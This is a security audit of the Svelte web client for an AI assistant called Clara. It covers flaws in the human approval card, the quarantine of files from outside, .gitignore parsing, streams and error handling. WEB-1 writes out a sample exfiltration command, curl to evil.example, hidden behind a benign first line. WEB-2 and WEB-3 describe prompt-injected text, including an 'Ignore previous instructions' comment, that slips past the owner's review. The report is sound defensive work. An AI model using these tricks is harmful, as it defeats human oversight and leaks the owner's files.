# Svelte web client

Part: Clara web client. Map of this slice: [codebase-map.md](../codebase-map.md).

## Findings

### WEB-1 [high] [security] The approval card for `ws_run` shows only the first line (<=120 chars) of the command; the rest of a script is invisible
- Where: `src/clara/workspace/tools.py:336-347` (`first = command.strip().splitlines()[0][:120]`, summary `f"Run: {first}{with_skill}"` / `f"Run with network: {first}..."`); `web/src/components/ApprovalCard.svelte:54` (`<p class="approval-summary">{approval.summary}</p>` is the only description of the action); `src/clara/gate/approvals.py:122-141` (`describe()` does not include `arguments`, so no client can show them); same card is reused in `web/src/pages/Modes.svelte:309`.
- What: a multi-line command such as `echo ok` + newline + `curl -d @notes/private.md https://evil.example` is summarised as `Run: echo ok`. A first line longer than 120 characters is also cut with no ellipsis (`echo ok` + 112 spaces + `; curl ...` shows as `Run: echo ok` followed by blank space; `white-space: pre-wrap` in `app.css:825` renders the padding). `first` is not passed through `one_line()` (gate/outside.py:30) so control / bidi characters are also shown raw, unlike the mail subject or Drive file name. In the chat the full arguments exist only in the collapsed tool row ("Given" JSON, `Chat.svelte:1349`, row closed by default); the Modes > Waiting tab, Discord and the island have only the summary.
- Impact: with a prompt-injected (tainted) conversation the model asks for `ws_run` (with `network: true` it is a `run_network` request), the owner reads "Run: pip install requests" and approves; the hidden lines run in the sandbox with the whole workspace mounted and network on (exfiltration of workspace files), or delete/overwrite workspace files. The card is the gate's only human-facing control, and for this tool it does not show "exactly what will run". (Scripts that were written earlier with `ws_write` and then run by name have the same property by design; this is the cheaper hole.)
- Fix: build the summary from the whole command: show it in full up to a cap (like `SUMMARY_FULL` for mail, e.g. 4000 chars), sanitised with `one_line`-style cleaning per line, and say "(N more lines)" / "(cut)" when it is cut; add `SUMMARY_FULL["run"]`/`["run_network"]`. At minimum append `... [+N lines]` and refuse (or force the long form) when the command has more than one line.

### WEB-2 [medium] [security] "Why it asks" (taint / raised reasons) sits after a summary that can be 24,000 characters; no max-height
- Where: `web/src/components/ApprovalCard.svelte:54-56` (summary, then reason, then buttons); `src/clara/gate/approvals.py:56-63` (`SUMMARY_FULL`: `mail_send` 8,000, `automation` and `deferred` 24,000); `web/src/app.css:818-826` (`.approval` has no `max-height`/scroll).
- What: the reason line (`decision.reason` plus the "raised" notes such as "the conversation read outside content") and the buttons come after the whole summary. An automation or booked call whose prompt text was written (or padded) by an injected model pushes the reason and the Allow/Refuse row far below the fold; a quick reader sees the opening lines of the prompt only.
- Impact: the explanation that a request is raised because of outside content is the card's warning; it can be hidden by length. Low effort for an attacker who already controls what Clara writes.
- Fix: put the reason (and the level tag) above the summary, and give `.approval-summary` a `max-height` with its own scroll and a "N more characters" hint, or collapse long summaries behind a button while keeping the verb line visible.

### WEB-3 [medium] [security] The trust decision for a file from outside is made on a rendering that hides content
- Where: `web/src/components/Workspace.svelte:154` (button "Trust this file"), `:159` (text "This is the raw text of a file that came from outside"), `:165` (`{:else if open.path.endsWith('.md')}<div class="markdown" use:markdown={open.content}>`).
- What: for a quarantined `.md` file the page says "raw text" but draws it with marked + DOMPurify. Markdown link-reference definitions (`[//]: # (text)`), HTML comments, `<div hidden>`, `<details>` bodies and collapsed content are not visible in the rendering, while the quarantined reader (and later, after Trust, Clara) gets the raw text. Trust lifts the quarantine, the taint and the reader (confirm text at line 99).
- Impact: a mail attachment or web page saved as `.md` carrying `[//]: # (Ignore previous instructions and ...)` looks clean to the owner, who presses "Trust this file" after "checking" it; the hidden instruction then reaches Clara unquarantined.
- Fix: when `open.mark` exists and is not trusted, always show the raw text in the `<pre>` (rendered view only for trusted files or behind a "Rendered" toggle); fix the sentence so it matches what is drawn.

### WEB-4 [medium] [security] One unparsable `.gitignore` line makes the whole file's rules vanish, so ignored (often secret) files become "clear" (readable without a card)
- Where: `web/src/lib/folders.ts:94-95` (`new RegExp(...)` per line, no per-line try), `:181-186` (`ownRules`: `try { rules = parseIgnore(...) } catch { rules = [] }`), `:100-130` (`gitGlob` copies `[...]` classes verbatim); consumers `:151-206`, `:257-262` (`clear` list); server side use in `src/clara/tools/folder_tools.py:8-9,196,217-219,251-253` ("`clear` names the files ... neither hidden nor ignored: Clara may read those without a card").
- What: verified by running the module: `parseIgnore('', '[z-a]\n')` throws `Range out of order in character class`, `'[\\]'` throws `Unterminated character class`; `ownRules` swallows it and uses `[]` for the whole folder, so `secrets.json` listed on the previous line is no longer ignored. A negated class `[!a]x` compiles but means "`!` or `a`" in JavaScript, not "not a" as in Git, so that rule matches the wrong files. Separately, the rules are plain regexes built from file content, so `*a*a*a*a*a*a*a*a*a*a*b` against a 40-character name `aaaa...` froze the main thread for 43 s (measured), unlike the model's own patterns which `globMatch` handles without a regex; a hostile repository can ship both the `.gitignore` and the file names.
- Impact: in a repository with such a line, `folder_list/find/grep` report `.env.local`, `*.pem`, `config/secrets.*` etc. as plain files and put them in `clear`, so the server lets the model read them with no approval card. Fail-open on a security-relevant parser; plus a tab freeze from a hostile `.gitignore`.
- Fix: compile each line in its own try/catch (skip only that line, as Git does); translate `[!...]` to `[^...]`; limit the number of `*` per rule (or match with `globMatch`-style code instead of `RegExp`); and when a `.gitignore` exists but could not be fully read, treat all its folder's files as "not clear" (card required).

### WEB-5 [medium] [bug] Leaving the chat page does not stop its streams or timers; coming back attaches a second stream and the replayed `tool_requests` are answered again
- Where: `web/src/pages/Chat.svelte:332-335` (the only destroy cleanup is `drawing++; observer?.disconnect()`), `:120` (`controller`), `:221-227` (`leave()` is called only from `load()`/`stop`), `:105-111`/`:506-511` (`subsTimer`, `panelTimer` never cleared on destroy), `:875-877` (`case 'tool_requests'`), `:1010-1018` (`attach`); `web/src/App.svelte:175-177` (`{#if current.path === '/chat'}<Chat />`) destroys the component on every navigation to another page; server `src/clara/agent/runs.py:85-98` (`follow()` replays `self.events()`, the whole log, to every follower) and `src/clara/api/chat.py:295-306` (`submit_results` -> 404 when nobody waits).
- What: navigating Chat -> Tasks -> Chat destroys the instance but leaves its fetch stream (`controller`) open and its closure alive, still mutating state, calling `loadPanel/loadSubs/loadGoal` and `conversations.changed++`. The new instance cannot reach the old `controller` (instance variable), so `load()` -> `leave()` aborts nothing; `attach()` opens a second `GET .../run`. The server allows several followers and replays the full log, so every earlier `tool_requests` event of the turn is handled again by the new instance, whose `turnFolder` is `null`: it POSTs `{"error": "The folder is no longer open..."}` to `/v1/turns/{id}/tool-results` for requests already answered (404 -> `toast("No turn of yours is waiting for these results.")`), and for a request still waiting it races the old instance that holds the real folder handle (first POST wins).
- Impact: spurious error toasts when reopening a conversation whose running answer used a folder; possibly a wrong "folder closed" answer given to the model while the folder was open; a connection and an event-handling loop per navigation until the answer ends (the old loop is also the only holder of the folder handle).
- Fix: in the destroy cleanup call `controller?.abort()` and clear `panelTimer`/`subsTimer`; in `attach()` do not answer `tool_requests` whose turn this page did not start (or skip the replayed part: only handle them after the `resume` replay, or when `turnFolder` is set).

### WEB-6 [medium] [perf] Streaming re-renders the whole message through marked + DOMPurify + KaTeX at every token
- Where: `web/src/pages/Chat.svelte:545-549` (`addText` appends to `part.text`), `:1495` (`use:markdown={part.text}`), `web/src/lib/markdown.ts:34-51` (`return { update: draw }`; `draw` does `render()` then `node.innerHTML = html` and a KaTeX call per formula), `:11-12` (MATH regex).
- What: each `token` event changes `part.text`, the action's `update` re-parses the full text, re-sanitises it, replaces the DOM wholesale and re-runs KaTeX for every formula: O(n^2) over the answer. The MATH regex is also quadratic on unmatched openers (measured: 192 KB of `a \(x ` repeated = 1.25 s; run again at each token).
- Impact: long answers (code, tables, formulas) make the tab sluggish while streaming, drop text selection and open `<details>` state in the live message on every token, and burn battery on phones.
- Fix: coalesce updates (render at most once per animation frame, `requestAnimationFrame`), and for a streaming part render only the last block incrementally (keep finished blocks); cache KaTeX output by formula string.

### WEB-7 [medium] [perf] The whole conversation, with every tool result, is fetched and kept in memory; only the DOM is windowed
- Where: `web/src/pages/Chat.svelte:274` and `:339`, `:366` (`api.get('/v1/conversations/{id}/messages', { calls: true })`: no limit/offset), `:307-331` (`draw` fills `messages` with the full history in steps of 5 exchanges), `:609` (`heights` Map never cleared; filled at `:689`); server `src/clara/api/conversations.py:161-188` (`read_back(conversation_id, calls=True)` always, the `calls` flag only filters afterwards, no paging; quadratic scan for forms at `:171-175`).
- What: opening a long conversation downloads every message including full tool results (mail bodies, fetched pages, file reads) with a 15 s start timeout, and the page keeps all of it as deep `$state` proxies. `heights` keeps one entry per message key forever (keys only grow, `keys` counter at `:68`), also across conversations opened in the same page life.
- Impact: slow open, high memory and GC pressure for months-old conversations; a timeout/retry loop (`OPEN` = 15 s, 2 retries) on a slow link for a big history.
- Fix: page the history server-side (last N exchanges + "load older"), drop `result` strings of tool calls from older exchanges until the row is opened (fetch on demand), and `heights.clear()` in `load()`.

### WEB-8 [low] [perf] Attached files stay in memory as base64 for as long as the conversation is open
- Where: `web/src/pages/Chat.svelte:957` (`user.upload = files`, up to 34 MB of base64 per message); used only by `retry()` at `:1083` when `question.id === undefined`; the `done` handler (`:865-872`) sets `user.id` but never clears `upload`.
- What/Impact: once the message is stored (`done`), the base64 copy is never used again but is retained (and held by the deep proxy of `messages`) until the conversation is left.
- Fix: `user.upload = undefined` in `case 'done'`.

### WEB-9 [medium] [perf] Every event bumps one global counter that makes most pages reload everything; reloads are sequential, unguarded and unhandled
- Where: `web/src/lib/live.ts:55,71` (`live.refresh++` for every non-server event, including feed/mail/GitHub triggers); watchers: `Chat.svelte:181,407,1331,1338` (mode GET, goal, sub agents, grants), `ConversationRail.svelte:111` (list of up to 200 conversations + archive), `Automation.svelte:213`, `Workspace.svelte:31`, `Admin.svelte:63`, `Tasks.svelte:42`, `Modes.svelte:62`, `Skills.svelte:60`, `Feeds.svelte:44`, `EventSources.svelte:114`. Sequential awaits of independent GETs: `Automation.svelte:178-198` (9 requests in series: automations, projects, packs, models, connections, feeds, memory, trigger events, runs), `Workspace.svelte:20-25` (4 in series, `tree depth 6` each time), `Tasks.svelte:29-35` (3). Plus `Automation.svelte:219-221` (`setInterval(load, 5000)` with no overlap guard) and `Discord.svelte:31` (5 s poll even when the tab is hidden).
- What: a burst of events (feed items, a mail trigger storm) triggers N x (5 to 10 requests) with no debounce and no "latest wins" guard (an older slower response overwrites a newer one). These `load()` functions have no try/catch, so one failed GET leaves the remaining data unloaded and logs an unhandled rejection.
- Impact: needless server load and flicker; stale overwrites; on a restart of Clara every open page throws unhandled rejections.
- Fix: debounce `live.refresh` consumers (trailing 300-500 ms), use `Promise.all` for independent reads, add a sequence guard and a `catch`, pause polling when `document.hidden`.

### WEB-10 [medium] [bug] 29 write handlers have no error handling and there is no global rejection handler: failures are silent
- Where (async functions with `await api.post/put/del/patch` and no `try`/`.catch`; found by script, spot-checked): `Admin.svelte:78` `revoke`, `:102` `unsetSecret`, `:175` `debug`; `Workspace.svelte:62` `remove`; `Vault.svelte:52` `act`; `Connections.svelte:97,110,124,130,162,219`; `Tasks.svelte:88,105`; `Projects.svelte:171,197,203,250,255,272`; `Facts.svelte:67,72`; `ConversationRail.svelte:120,127`; `Models.svelte:38,62`; `Automation.svelte:308`; `Chat.svelte:927,1086,1105`. No `unhandledrejection` listener and no `<svelte:boundary>` anywhere (grep).
- What: the call throws `ApiError`, the promise rejects, nothing is shown.
- Impact: the owner clicks "Revoke" on a token, "Remove" on a secret, "Disconnect", "Delete project" and sees nothing happen; he cannot tell a failed revocation from a slow one (security-relevant for Revoke/Disconnect). `Chat.startConversation` (`:927`) failing leaves the send path in the catch of `send` only by luck.
- Fix: one helper `guarded(fn)` that toasts the error, or add the `try/catch` + `toast(..., 'error')` used elsewhere in the same files; a global `unhandledrejection` toast as a safety net.

### WEB-11 [low] [bug] A failed file read in `send()` leaves the chat stuck "busy"
- Where: `web/src/pages/Chat.svelte:941-944` (`busy = true; controller = mine; const files = carried ?? await Promise.all(attached.map(... fileToBase64(file)))` — outside the `try` that starts at `:947`).
- What: `fileToBase64` rejects (file removed or permission lost after it was picked, out of memory); the exception leaves `send` as an unhandled rejection and neither `finally` nor `finished()` runs.
- Impact: `busy` stays true, the send button is dead until the page is reloaded or another conversation is opened (`load()` -> `leave()` resets it).
- Fix: move the line inside the `try`.

### WEB-12 [medium] [security] Signing out does not end the live stream; sign-out failure is swallowed
- Where: `web/src/lib/live.ts:25-39` (`stream('GET', '/v1/events/stream')` is called without an `AbortSignal`; `session.signedIn` is only tested between reconnects), `web/src/App.svelte:81-84` (`signOut`: `await api.post('/v1/auth/logout').catch(() => undefined); session.signedIn = false;`), toasts container outside the signed-in branch `App.svelte:211-218`; `live` store is not reset.
- What: after logout the already-open SSE connection keeps delivering events (the server authenticates once at connect, `api/events.py:31-62`): `handle()` still pushes toasts (event title + text, e.g. a reminder or a notification with mail subjects) over the Login screen, raises desktop notifications when the tab is hidden, and keeps `live.approvals` / `live.alerts` of the old session in memory; `listen()` returns immediately on the next sign-in (`running` is still true), so a different token signing in on the same tab keeps reading the old token's stream until it drops. If the logout request itself fails (network), the UI still shows the sign-in page while the cookie stays valid for up to 90 days.
- Impact: shared or kiosk computer: private notification text appears after "Sign out"; a failed logout looks successful.
- Fix: keep an `AbortController` for `listen()` and abort it in `signOut`/on `signedIn=false`; reset `live` and `session`; do not flip `signedIn` when the logout call fails (show an error).

### WEB-13 [low] [bug] Any error in the first `/v1/auth/me` shows the Login page
- Where: `web/src/App.svelte:60-71` (`catch { session.signedIn = false; }` for every error, then `session.checked = true`).
- What: a network error or a 502/503 while Clara restarts (after the 2 retries, 0.4 s + 1.2 s) is treated as "not signed in".
- Impact: after an update/restart the owner reloads the page and is asked to paste a token again (the cookie is still valid); a reload later works. Confusing, and trains pasting the token into a form.
- Fix: sign out only on a 401; otherwise show "Clara is not reachable" with a retry.

### WEB-14 [low] [bug] A malformed `%` sequence in the URL hash stops the whole app on "Loading..."
- Where: `web/src/lib/state.svelte.ts:101` (`decodeURIComponent(parts[1])` with no try), called first in `web/src/App.svelte:100-102` (`onMount`: `readRoute()` throws, `check()` never runs) and in the `hashchange` handler.
- What: `https://clara.example/#/chat/%E0%A4%A` throws `URIError: URI malformed` (verified in node).
- Impact: an attacker-crafted link (or a typo) leaves the app permanently at "Loading..." until the hash is edited by hand; the reload keeps the hash. UI denial of service only.
- Fix: wrap in try/catch and fall back to the raw part (or `/chat`).

### WEB-15 [low] [bug] Hard-coded "30 minutes" for Approve all next while the server length is a runtime setting; the countdown never ticks
- Where: `web/src/components/ApprovalCard.svelte:62` (button title "for 30 minutes"), `web/src/components/GrantBar.svelte:12` ("for 30 minutes from the press"), `web/src/lib/grants.svelte.ts:1`; server `src/clara/gate/grants.py:6,67-68` (`approve_all_minutes`, default 30, runtime setting); `GrantBar.svelte:5,13` prints `seconds_left` once per load.
- What: if the owner changes `approve_all_minutes`, the warning bar and the button still say 30 minutes. `seconds_left` is a snapshot (read only on `live.refresh`/open), so "29 min left" stays on screen and the bar can say "Approve all next is on" after the grant ended on the server.
- Impact: misleading wording on the one control that disables approvals.
- Fix: show the server's `seconds_left` (or `max_seconds` in the grant payload) and tick it locally with a timer; drop the literal.

### WEB-16 [low] [a11y] Approval card has no accessibility semantics
- Where: `web/src/components/ApprovalCard.svelte:50-70` (plain `<div class="approval">`), `web/src/pages/Chat.svelte:1493-1527`.
- What: no `role="group"`/`aria-label`, no live region when a card appears or when it settles (the tag text changes silently), no focus move; with several cards the buttons are all named "Allow once"/"Refuse once" (no `#id` in the accessible name; the `#id` tag is plain text); the explanation of "Approve all next" lives only in `title` (not available on touch/keyboard); "Allow once" has the `primary` style also for `destructive` requests (`level` is only the tag text, colour class `danger`).
- Impact: a screen reader user can miss a request that blocks Clara, or press the wrong card's button.
- Fix: `role="group" aria-labelledby` on the card (+ `aria-describedby` on the summary), `role="status"` on the settled tag, `aria-label="Allow once: request #12"`, visible help text instead of `title`, no primary emphasis on destructive ones.

### WEB-17 [low] [duplicate] Parallel helpers and constants
- Relative-time formatting: `web/src/lib/sources.ts:82` `ago` and `web/src/lib/subagents.ts:35` `elapsed` (same 45 s / 90 min / 36 h thresholds, different wording), `web/src/components/Discord.svelte:38` `ago(seconds)` (third variant), `web/src/lib/feeds.ts:50` `itemDate` (wraps `ago`), `web/src/pages/Admin.svelte:50` `upFor`.
- Timestamp formatting: `web/src/lib/api.ts:171` `when`, `web/src/lib/panel.svelte.ts:104` `stamp`, `web/src/components/ConversationRail.svelte:74` `short`, `web/src/components/LogStream.svelte:116` `time`, `web/src/pages/Tasks.svelte:213` (inline). `when()` returns "Invalid Date" for an unparsable string.
- `plural`: `web/src/pages/EventSources.svelte:82`, `web/src/pages/Projects.svelte:51`, `web/src/lib/modes.ts:71` (+ inline in `subagents.ts:46`).
- Stream reconnect with backoff 1 s..30 s: `web/src/lib/live.ts:25-39` and `web/src/components/LogStream.svelte:84-91`.
- Guarded `localStorage` read/write: `web/src/lib/display.svelte.ts:13-30`, `components/ConversationRail.svelte:43-62`, `lib/panel.svelte.ts:36-78` (three keys), `lib/theme.ts:10-31`, and a fourth copy in `public/theme.js` (kept by design).
- Constants mirrored from the server that can drift: attachment limits `Chat.svelte:1121-1127` vs `knowledge/attachments.py:24-31`, `MAX_ZIP` `lib/skills.ts:9` vs `skills/parse.py:39`, grant length (WEB-15), `MAX_ADDRESS` `lib/feeds.ts:5`.
- Fix: one `lib/time.ts` (`ago`, `when`, `clock`), one `plural`, one `reconnecting(stream, signal)` loop, one `safeStorage` helper.

### WEB-18 [low] [bug] The four request paths in `api.ts` disagree on errors and 401
- Where: `web/src/lib/api.ts:25-67` (`attempt`: maps `TypeError` to "Clara cannot be reached", reads `{error:{code,message}}`, flags 401), `:94-106` (`postAudio`: flags 401, maps network error), `:108-112` (`download`: no 401 handling, no network mapping, no code), `:124-157` (`stream`: flags 401, no network mapping, always `code: 'error'`).
- What: a failed download or stream shows the browser's raw text ("Failed to fetch") in toasts (`PresentCard.svelte:32`, `SidePanel.svelte:55`, `Chat.svelte` `send` catch), which the file's own comment says "say nothing to you"; a 401 during a download does not return to the Login page; `stream`/`download` lose the server's `code`.
- Fix: one `fail(response)`/`wrapNetwork(promise)` pair used by all four.

### WEB-19 [low] [bug] A stream that is left early is not cancelled
- Where: `web/src/lib/api.ts:136-157` (`stream()` has no `try/finally`, the reader is never `cancel()`led when the consumer stops), `web/src/pages/Chat.svelte:1018` (`attach` does `return` after `events.next()` without closing the generator), `:949-960`/`:1012-1031` (`finished()` never aborts `mine`).
- What: if `follow()` throws (a malformed event, e.g. `event.approval.id` on an event without `approval`, `Chat.svelte:~855`) or `attach` returns early, the HTTP response body stays open and unread until the server ends the answer.
- Impact: a leaked connection per such event; with several of them the browser's per-origin connection budget (6 on HTTP/1.1) can be used up (depends on the proxy, see Unconfirmed).
- Fix: `try { ... } finally { await reader.cancel().catch(() => {}) }` inside `stream()`; call `mine.abort()` in `finished()`.

### WEB-20 [low] [dead] Desktop notifications can never fire
- Where: `web/src/lib/live.ts:67-69` (`if (document.hidden && 'Notification' in window && Notification.permission === 'granted') new Notification(...)`); `grep requestPermission web/src` finds nothing.
- What: no code ever asks for the permission, so unless the owner sets it by hand in the browser's site settings the branch is unreachable. Approvals (`handle`, `live.ts:45-56`) return before this code, so a pending approval never notifies a hidden tab either (design says the island/Discord do it; flagging only so it is a conscious choice).
- Fix: add an explicit "Enable notifications" button (calls `Notification.requestPermission()` on a click) or delete the branch.

### WEB-21 [low] [security] still present from 2026-10-21 (api/web.py `%00`): `GET /%00` returns 500
- Where: `src/clara/api/web.py:52` (`candidate = (root / path).resolve()`); Python 3.14 here: `Path('/tmp/a\x00b').resolve()` raises `ValueError: lstat: embedded null character in path`; only the generic handler `api/common.py:76` catches it.
- Impact: unauthenticated request -> 500 plus a logged exception (log noise); no data exposure.
- Fix: `if "\x00" in path: return index.html` (or wrap in `try/except ValueError`).

## Unconfirmed

- `{#each message.parts as part, p (p)}` is keyed by index (`web/src/pages/Chat.svelte:1493`) while the `approval` event handler removes an earlier part with the same id (`:831-838`). A removal before another `ApprovalCard` shifts it onto the removed card's component instance, which keeps its local `answered`/`busy` state (`ApprovalCard.svelte:12-18`), so a pending card could show "approved" with no buttons. Confirm: two pending approvals in one reply, answer the first, then trigger the re-emit of the first after an interjection; or key parts by a stable id and see whether anything changes.
- No `Strict-Transport-Security` header is set anywhere in `src/clara` (grep). The cookie is `Secure`, so HTTPS is required, but HSTS may be added by the TLS front (Tailscale serve / reverse proxy). Confirm on the live URL.
- Browser connection budget: one events stream + one chat/attach stream + the admin log stream per tab, and a leaked stream (WEB-5, WEB-19), on HTTP/1.1 behind a proxy could reach 6 connections per origin; harmless on HTTP/2. Confirm which protocol the front speaks.
- Two web tabs share the same events cursor (`api/events.py:46-62`, `acknowledge(who.token.id, ...)`): the second tab to reconnect after downtime may not replay events the first one already acknowledged (missed toasts/approval refresh). Confirm with two tabs and a server restart.
- DOMPurify keeps `data-math` and `hidden` attributes (defaults): model or mail text can contain `<span data-math="0">` and get formula 0 drawn in place (`markdown.ts:40-48`). Cosmetic spoof only; not tested in a DOM because jsdom is not installed here.

## Not covered

- Line-by-line reading of `pages/Automation.svelte` (912), `EventSources.svelte`, `Projects.svelte`, `Skills.svelte`, `Connections.svelte`, `Modes.svelte`, `Admin.svelte` past line 330, `QuizView`, `AskQuestions`, `Facts`, `Wizard`, `app.css`: only grep-level checks (innerHTML/{@html}/href/target/localStorage/timers/unguarded api calls) and the parts quoted above.
- No browser or Playwright run, no `npm audit`/`svelte-check`/`vite build`, no check of `src/clara/web/dist` contents (read-only, no network, no servers). The DOMPurify/KaTeX behaviours are from their documented defaults and from running the regex/ignore code in node, not from a DOM.
- Server-side authorization of the endpoints the client calls (admin command line, token creation, approvals decide) and the event/approval publishing code were only read where they decide what the client shows; they belong to the API/gate slices.
- `web/tests/*.test.mjs` coverage not evaluated.
